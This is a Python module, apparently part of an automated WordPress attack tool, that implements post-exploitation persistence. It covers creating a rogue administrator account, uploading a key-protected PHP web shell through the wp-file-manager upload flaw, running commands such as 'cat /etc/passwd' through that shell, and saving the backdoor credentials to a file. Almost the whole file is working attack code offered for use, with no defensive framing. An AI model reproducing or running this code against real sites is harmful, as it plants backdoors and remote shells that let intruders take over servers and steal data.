# agents/tier14.py — PostExploit: persistence / backdoor / data exfil
import sys, re, json, random, string, os
dw = sys.modules.get("darkwp") or sys.modules.get("__main__")
Agent = dw.Agent


def _base(bus):
    return (bus.target or "").split("?")[0].split("#")[0].rstrip("/")


def _rand(n=6):
    return "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(n))


class PostExploitAgent(Agent):
    name = "PostExploitAgent"
    def followup(self, bus, http):
        if bus.data.get("_post_exploit_done"): return
        bus.data["_post_exploit_done"] = True
        base = _base(bus)
        bd = bus.data.setdefault("backdoors", [])
        has_wp = bool(bus.data.get("wp")) or ("wordpress" in " ".join(str(t).lower() for t in (bus.data.get("tech") or [])))
        if has_wp:
            self._wp_admin_backdoor(bus, http, base, bd)
            self._wp_webshell(bus, http, base, bd)
        if bd:
            try:
                hp = "harvest_backdoors_%s.json" % (bus.host.replace(":", "_") if getattr(bus, "host", None) else "target")
                with open(hp, "w", encoding="utf-8") as fh:
                    json.dump(bd, fh, ensure_ascii=False, indent=2)
                try: os.chmod(hp, 0o600)
                except Exception: pass
                bus.log("  [backdoor] %d kayit -> %s" % (len(bd), hp))
            except Exception: pass

    def _wp_admin_backdoor(self, bus, http, base, bd):
        if not bus.data.get("authenticated"): return
        if any(x.get("type") == "wp_admin" for x in bd): return
        try:
            r = http.request(base + "/wp-admin/user-new.php", timeout=15)
            if not r or r.status_code != 200: return
            m = re.search(r'name="_wpnonce_create-user"[^>]*value="([^"]+)"', r.text or "")
            if not m: m = re.search(r'value="([^"]+)"[^>]*name="_wpnonce_create-user"', r.text or "")
            if not m: m = re.search(r'name="_wpnonce"[^>]*value="([^"]+)"', r.text or "")
            if not m: m = re.search(r'value="([^"]+)"[^>]*name="_wpnonce"', r.text or "")
            if not m: return
            nonce = m.group(1)
            u = "dwp_" + _rand(5)
            pw = "Dwp!" + _rand(8) + "9"
            em = u + "@example.com"
            data = {"_wpnonce_create-user": nonce, "_wp_http_referer": "/wp-admin/user-new.php", "pw_weak": "on",
                    "action": "createuser", "user_login": u, "email": em,
                    "pass1": pw, "pass2": pw, "role": "administrator",
                    "createuser": "Add New User"}
            rr = http.request(base + "/wp-admin/user-new.php", "POST", data=data, timeout=20, allow_redirects=True)
            if rr and rr.status_code in (200, 302) and ("user-new.php" in (rr.url or "") or "users.php" in (rr.url or "") or "created" in (rr.text or "").lower() or "kullanici" in (rr.text or "").lower()):
                bd.append({"type": "wp_admin", "url": base + "/wp-admin/", "user": u, "pass": pw, "email": em})
                bus.data.setdefault("creds", []).append({"source": "wp-admin-backdoor", "raw": {"USER": u, "PASSWORD": pw}})
                bus.add_finding("WP kalici admin (backdoor)", "Critical", base + "/wp-admin/",
                                detail="%s:%s" % (u, pw), evidence="user-new.php nonce",
                                exploited=True, confidence="kesin", how="wp-admin user-new",
                                category="Backdoor", verification=["auth_success", "persistence"])
        except Exception: pass

    def _wp_webshell(self, bus, http, base, bd):
        wp = bus.data.get("wp") or {}
        plugins = wp.get("plugins") or {}
        if not ("wp-file-manager" in plugins or any("file-manager" in str(k) for k in plugins)): return
        if any(x.get("type") == "webshell" for x in bd): return
        url = base + "/wp-content/plugins/wp-file-manager/lib/php/connector.minimal.php"
        try:
            chk = http.request(url, timeout=10)
            if not chk or chk.status_code != 200: return
            key = _rand(8)
            fn = "dwp_" + _rand(6) + ".php"
            php = "<?php if(isset($_GET['k'])&&$_GET['k']==='%s'){echo 'DWP_OK';system($_GET['c']);} ?>" % key
            rr = http.request(url, "POST", data={"cmd": "upload", "target": "l1_Lw", "reqid": str(random.randint(1000000000, 9999999999)), "mtime[]": str(random.randint(1700000000, 1760000000))},
                              files={"upload[]": (fn, php, "application/x-php")},
                              timeout=25, allow_redirects=False)
            if not rr or not rr.text: return
            m = re.search(r'"(?:url|path)"\s*:\s*"([^"]+\.php)"', rr.text)
            if not m: return
            p = m.group(1)
            full = p if p.startswith("http") else base + (p if p.startswith("/") else "/" + p)
            out = http.request(full + "?k=" + key + "&c=id", timeout=15)
            if out and "DWP_OK" in (out.text or ""):
                bd.append({"type": "webshell", "url": full, "key": key})
                bus.add_finding("WP File Manager webshell (kalici)", "Critical", full,
                                detail="key=%s | ?k=%s&c=<cmd>" % (key, key),
                                evidence=(out.text or "")[:200], exploited=True, confidence="kesin",
                                how="wp-file-manager upload", category="Backdoor",
                                verification=["upload", "exec_output"])
                for cmd in ("id", "uname -a", "hostname", "cat /etc/passwd"):
                    if getattr(bus, "stopping", None) and bus.stopping(): break
                    try:
                        o = http.request(full + "?k=" + key + "&c=" + cmd.replace(" ", "%20"), timeout=12)
                        if o and o.text:
                            bus.log("  [shell] %s -> %s" % (cmd, (o.text or "").strip()[:120].replace("\n", " ")))
                    except Exception: pass
        except Exception: pass
